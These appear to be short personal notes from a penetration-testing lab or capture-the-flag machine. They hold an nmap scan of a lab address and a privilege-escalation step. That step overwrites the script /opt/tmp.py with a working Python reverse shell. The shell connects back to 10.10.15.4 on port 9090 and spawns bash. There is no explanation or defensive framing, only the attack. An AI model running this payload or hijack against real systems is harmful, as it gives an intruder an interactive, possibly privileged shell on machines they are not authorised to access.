└─$ nmap -p 1-10000 -T4 -A -v 10.129.62.236    
privesc via 

cat /opt/tmp.py

cat << 'EOF' > /opt/tmp.py
#!/usr/bin/env python
import socket,os,pty

s=socket.socket()
s.connect(("10.10.15.4",9090))
os.dup2(s.fileno(),0)
os.dup2(s.fileno(),1)
os.dup2(s.fileno(),2)
pty.spawn("/bin/bash")
EOF


